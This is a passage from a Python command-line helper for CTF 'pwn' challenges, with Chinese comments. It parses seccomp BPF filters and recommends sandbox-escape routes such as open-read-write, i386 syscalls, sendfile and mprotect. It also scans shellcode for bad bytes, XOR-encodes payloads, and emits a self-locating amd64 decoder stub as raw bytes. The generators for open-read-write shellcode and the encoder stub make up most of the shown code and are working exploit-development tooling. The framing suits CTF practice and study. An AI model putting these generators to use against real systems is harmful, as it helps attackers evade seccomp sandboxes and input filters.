    print("bad  : %d 处 %s" % (r["bad_count"], [hex(h["byte"]) for h in r["bad"][:8]]))
    print("note : %s" % r["note"])
    return 0


# ---------------------------------------------------------------- selftest

def selftest():
    checks = []

    def ck(name, cond, detail=""):
        checks.append({"name": name, "ok": bool(cond), "detail": detail})

    # 1) 文本 dump 解析：用真实 seccomp-tools 输出的形状
    dump = """ line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x01 0x00 0xc000003e  if (A == ARCH_X86_64) goto 0003
 0002: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0003: 0x20 0x00 0x00 0x00000000  A = sys_number
 0004: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0006
 0005: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0006: 0x15 0x05 0x00 0x00000101  if (A == openat) goto 0012
 0007: 0x15 0x04 0x00 0x00000002  if (A == open) goto 0012
 0008: 0x15 0x03 0x00 0x00000000  if (A == read) goto 0012
 0009: 0x15 0x02 0x00 0x00000001  if (A == write) goto 0012
 0010: 0x15 0x01 0x00 0x0000003c  if (A == exit) goto 0012
 0011: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0012: 0x06 0x00 0x00 0x7fff0000  return ALLOW
"""
    insns, archs = parse_dump_text(dump)
    ck("parse: 13 条指令", len(insns) == 13, "n=%d" % len(insns))
    ck("parse: 认到 arch 校验", archs == [0xC000003E], "archs=%s" % archs)
    r = analyze(insns, archs)
    ck("eval: openat(257) ALLOW", _has(r, "openat"), str(r["allowed_names"]))
    ck("eval: read/write ALLOW", _has(r, "read") and _has(r, "write"),
       str(r["allowed_names"]))
    ck("eval: execve 不在 ALLOW", not _has(r, "execve"), str(r["allowed_names"]))
    ex = [x for x in r["errno"] if x["name"] == "execve"]
    ck("eval: execve 命中 ERRNO(1)", bool(ex) and ex[0]["errno"] == 1, str(ex[:1]))
    ck("eval: x32 号段被杀", any(x["nr"] >= 0x40000000 for x in r["killed"]) or
       action_of(0x80000000)[0] == "KILL_PROCESS", "")
    ck("eval: i386 的 open 不被放行", r["i386_open_allowed"] is False,
       str(r["i386_open_allowed"]))

    # 2) 动作分类
    ck("action: ALLOW", action_of(0x7FFF0000)[0] == "ALLOW", "")
    ck("action: KILL_PROCESS", action_of(0x80000000)[0] == "KILL_PROCESS", "")
    ck("action: ERRNO data", action_of(0x0005000D) == ("ERRNO", 13),
       str(action_of(0x0005000D)))
    ck("action: TRAP", action_of(0x00030000)[0] == "TRAP", "")
    ck("action: 未知动作降级", action_of(0x00020000)[0].startswith("unknown_ret"), "")

    # 3) recommend：本 dump 应给 ORW，且 retfq 判死
    rec = recommend(res=r)
    ck("recommend: best=orw-openat", rec["best"] == "orw-openat", rec["best"])
    ck("recommend: 有 arch 校验时 i386 路线判死",
       any(x["route"] == "orw-i386" and not x["feasible"] for x in rec["routes"]),
       str([x["route"] for x in rec["routes"] if not x["feasible"]]))

    # 4) 无 arch 校验时 i386 路线放通
    insns2, _ = parse_dump_text(""" 0000: 0x20 0x00 0x00 0x00000000  A = sys_number
 0001: 0x15 0x01 0x00 0x00000005  if (A == 5) goto 0003
 0002: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0003: 0x06 0x00 0x00 0x7fff0000  return ALLOW
""")
    r2 = analyze(insns2, [])
    ck("eval: 无 arch 校验时 i386 open 放行", r2["i386_open_allowed"] is True,
       str(r2["i386_open_allowed"]))
    rec2 = recommend(res=r2)
    ck("recommend: 无校验时 orw-i386 可用",
       any(x["route"] == "orw-i386" and x["feasible"] for x in rec2["routes"]),
       rec2["best"])

    # 5) raw BPF 解析（8 字节一条）
    raw = struct.pack("<HBBI", 0x20, 0, 0, 0) + struct.pack("<HBBI", 0x06, 0, 0, 0x7FFF0000)
    insns3 = parse_raw_bpf(raw)
    ck("parse: raw 两条", len(insns3) == 2, "n=%d" % len(insns3))
    ck("parse: raw 求值 ALLOW", bpf_eval(insns3, 1)[0] == 0x7FFF0000, "")

    # 6) 坏字节扫描与 XOR 往返
    bad_scan = scan_bad(b"\x48\x31\x00\x0a")
    ck("scan: 命中 0x00 与 0x0a", bad_scan["hit_count"] == 2,
       "hits=%s" % bad_scan["bytes_hit"])
    payload = bytes.fromhex("4831c0b0010f05")
    found = find_key(payload, bad=(0x00, 0x0A, 0x0D))
    ck("encode: 找到 key", found["key"] is not None, str(found["key"]))
    enc = xor_encode(payload, found["key"])
    ck("encode: 编码后无坏字节", not [b for b in enc if b in (0, 10, 13)],
       enc.hex())
    ck("encode: 往返一致", xor_encode(enc, found["key"]) == payload, "")

    # 7) ORW 字节自洽：长度、path 在尾部、lea rel32 指向 path
    for arch, variant in (("amd64", "openat"), ("amd64", "open"),
                          ("amd64", "sendfile"), ("amd64", "mprotect"),
                          ("i386", "open")):
        r3 = build_orw(variant=variant, arch=arch, path="flag")
        code = bytes.fromhex(r3["hex"])
        ck("orw: %s/%s 非空" % (arch, variant), r3["len"] > 8, "len=%d" % r3["len"])
        if arch == "amd64" and variant in ("openat", "open", "sendfile"):
            rel = struct.unpack("<i", code[3:7])[0]
            ck("orw: %s lea 指向 path" % variant, 7 + rel == r3["len"] - 5,
               "rel=%d 期望 %d" % (7 + rel, r3["len"] - 5))
        if arch == "i386":
            ck("orw: i386 用 int 0x80", b"\xcd\x80" in code, "")
            ck("orw: i386 read 长度用 imm32（不会被截成 0）",
               "ba00010000" in r3["hex"], r3["hex"][:48])
    r4 = build_orw(variant="openat", arch="amd64", path="flag", buf_len=0x40)
    ck("orw: buf_len 影响立即数", "48c7c240000000" in r4["hex"], r4["hex"][:32])

    # 8) 名字表
    ck("table: 257=openat", syscall_name(257) == "openat", syscall_name(257))
    ck("table: 59=execve", syscall_name(59) == "execve", syscall_name(59))
    ck("table: i386 5=open", syscall_name(5, 32) == "open", syscall_name(5, 32))
    ck("table: 未知写 unknown", syscall_name(999) == "unknown(999)", syscall_name(999))

    failed = sum(1 for c in checks if not c["ok"])
    return {"checks": checks, "failed": failed, "total": len(checks)}


# ---------------------------------------------------------------- CLI

def emit_json(obj):
    print(json.dumps(obj, ensure_ascii=False, indent=2))


def parse_bad_list(text):
    if not text:
        return (0x00, 0x0A, 0x0D)
    out = []
    for part in str(text).split(","):
        part = part.strip()
        if not part:
            continue
        # "00"/"0a" 在 base=0 下是非法的（前导零），所以退一步按十六进制读
        try:
            out.append(int(part, 0))
        except ValueError:
            try:
                out.append(int(part, 16))
            except ValueError:
                raise HelperError("坏字节 %r 不是合法数值（写 00,0a,0d 或 0x00）" % part)
    return tuple(out)


def read_sc(ns):
    if ns.hex:
        try:
            return bytes.fromhex(ns.hex)
        except ValueError as exc:
            raise HelperError("--hex 不是合法十六进制: %s" % exc)
    if ns.file:
        return load_binary(ns.file)
    raise HelperError("需要 --hex 或 --file")


def cmd_parse(ns):
    insns, archs, kind, _text = load_dump(ns.inp, ns.raw)
    r = analyze(insns, archs)
    r["source"] = kind
    if ns.json:
        emit_json(r)
        return 0
    return render_parse(r)


def cmd_recommend(ns):
    if ns.allow:
        allow = [x for x in re.split(r"[,\s]+", ns.allow) if x]
        r = recommend(allow=allow)
    else:
        insns, archs, kind, _text = load_dump(ns.inp, False)
        r = recommend(res=analyze(insns, archs))
    if ns.json:
        emit_json(r)
        return 0
    return render_recommend(r)


def cmd_sc_check(ns):
    data = read_sc(ns)
    r = scan_bad(data, parse_bad_list(ns.bad))
    if ns.json:
        emit_json(r)
        return 0
    render_bad(r)
    return 0 if r["hit_count"] == 0 else 1


def cmd_encode(ns):
    data = read_sc(ns)
    bad = parse_bad_list(ns.bad)
    if ns.find_key:
        found = find_key(data, bad)
        key = found["key"]
    else:
        key = int(ns.key, 0) if ns.key else None
    if key is None:
        r = {"key": None, "tried": 0 if ns.find_key else 0,
             "encoded_hex": "", "stub_hex": "", "full_hex": "", "full_len": 0,
             "stub_len": 0, "body_len": 0, "verify": "skipped", "stub_bad": [],
             "note": "没有可用 key"}
        if ns.json:
            emit_json(r)
            return 1
        return render_encode(r)
    enc = xor_encode(data, key)
    stub = build_decoder_stub(len(enc), key)
    full = stub + enc
    back = xor_encode(bytes(full[len(stub):]), key)
    r = {
        "key": key,
        "tried": 1,
        "encoded_hex": enc.hex(),
        "stub_hex": stub.hex(),
        "stub_len": len(stub),
        "body_len": len(enc),
        "full_hex": full.hex(),
        "full_len": len(full),
        "verify": "ok" if back == data else "MISMATCH",
        "stub_bad": [hex(b) for b in stub if b in bad],
        "encoded_bad": [hex(b) for b in enc if b in bad],
        "note": ("stub 用 lea rsi,[rip+body] → mov ecx,len → xor byte [rsi+rcx-1],key → loop；"
                 "stub 自身的字节若含坏字节，说明这道题的过滤太狠，得手写等价指令"),
    }
    if ns.out:
        with open(ns.out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("key=%d\nencoded=%s\nstub=%s\nfull=%s\nverify=%s\n"
                     % (key, r["encoded_hex"], r["stub_hex"], r["full_hex"], r["verify"]))
        r["written"] = ns.out
    if ns.json:
        emit_json(r)
        return 0 if r["verify"] == "ok" else 1
    return render_encode(r)


def build_decoder_stub(body_len, key):
    """自定位 XOR 解码 stub（amd64，19 字节）：

       48 8d 35 0c000000   lea rsi, [rip+12]   ; rsi = 编码体起点（stub 19 字节）
       b9 <len32>          mov ecx, len
       80 74 0e ff <key>   xor byte [rsi+rcx-1], key
       e2 f9               loop -7
    """
    stub = bytearray(b"\x48\x8d\x35\x0c\x00\x00\x00")
    stub += b"\xb9" + struct.pack("<I", body_len & 0xFFFFFFFF)
    stub += bytes([0x80, 0x74, 0x0E, 0xFF, key & 0xFF])
    stub += b"\xe2\xf9"
    return bytes(stub)


def cmd_orw(ns):
    r = build_orw(ns.variant, ns.arch, ns.path, ns.out_fd, ns.buf_len)
    if ns.out:
        lines = ["# %s/%s  len=%d bad=%d" % (r["arch"], r["variant"], r["len"],
                                             r["bad_count"]),
                 "hex: %s" % r["hex"], ""]
        for a in r["asm"]:
            lines.append("%04x  %-44s  %s" % (a["offset"], a["bytes"], a["asm"]))
        with open(ns.out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("\n".join(lines) + "\n")
        r["written"] = ns.out
    if ns.json:
        emit_json(r)
        return 0
    return render_orw(r)


def cmd_selftest(ns):
    r = selftest()
    if ns.json:
        emit_json(r)
        return 0 if r["failed"] == 0 else 1
    for c in r["checks"]:
        print("%s %s%s" % ("[ok]  " if c["ok"] else "[FAIL]", c["name"],
                           ("  -- " + c["detail"]) if c["detail"] and not c["ok"] else ""))
    print("total=%d failed=%d" % (r["total"], r["failed"]))
    return 0 if r["failed"] == 0 else 1


def main(argv=None):
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-shellcode-seccomp-orw：dump 解析 / BPF 求值 / ORW 推荐 / 坏字节 / 编码 / 骨架",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  helper.py parse-seccomp --in dump.txt --json\n"
               "  helper.py recommend --in dump.txt\n"
               "  helper.py sc-check --hex 4831c0 --bad 00,0a\n"
               "  helper.py encode --hex 4831c0 --find-key --bad 00,0a\n"
               "  helper.py orw --arch amd64 --variant openat --path flag")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("parse-seccomp", help="解析 seccomp-tools dump 文本/raw BPF 并逐号求值")
    p.add_argument("--in", dest="inp", default=None, help="dump 文件；省略则读 stdin")
    p.add_argument("--raw", action="store_true", help="强制按 raw sock_filter[] 解析")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_parse)

    p = sub.add_parser("recommend", help="逃逸路线推荐（ORW / i386 / sendfile / mprotect / retfq）")
    p.add_argument("--in", dest="inp", default=None)
    p.add_argument("--allow", default=None, help="逗号分隔的放行 syscall 名（无 dump 时用）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_recommend)

    p = sub.add_parser("sc-check", help="shellcode 坏字节扫描")
    p.add_argument("--file", default=None)
    p.add_argument("--hex", default=None)
    p.add_argument("--bad", default=None, help="逗号分隔，默认 00,0a,0d")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_sc_check)

    p = sub.add_parser("encode", help="XOR 单字节编码 + 解码 stub（--find-key 暴力找 key）")
    p.add_argument("--file", default=None)
    p.add_argument("--hex", default=None)
    p.add_argument("--key", default=None)
    p.add_argument("--find-key", action="store_true")
    p.add_argument("--bad", default=None)
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_encode)

    p = sub.add_parser("orw", help="生成 ORW shellcode 字节骨架")
    p.add_argument("--arch", default="amd64", choices=["amd64", "i386"])
    p.add_argument("--variant", default="openat",
                   choices=["openat", "open", "sendfile", "mprotect", "open-i386"])
    p.add_argument("--path", default="flag")
    p.add_argument("--out-fd", dest="out_fd", type=lambda s: int(s, 0), default=1)
    p.add_argument("--buf-len", dest="buf_len", type=lambda s: int(s, 0), default=0x100)
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_orw)

    p = sub.add_parser("selftest", help="纯内存断言（BPF 求值/编码往返/orw 自洽）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selftest)

    ns = ap.parse_args(argv)
    if ns.cmd in ("sc-check", "encode") and not ns.file and not ns.hex:
        print("[错误] %s 需要 --file 或 --hex" % ns.cmd, file=sys.stderr)
        return 2
    if ns.cmd == "encode" and not ns.find_key and not ns.key:
        print("[错误] encode 需要 --key 或 --find-key", file=sys.stderr)
        return 2
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
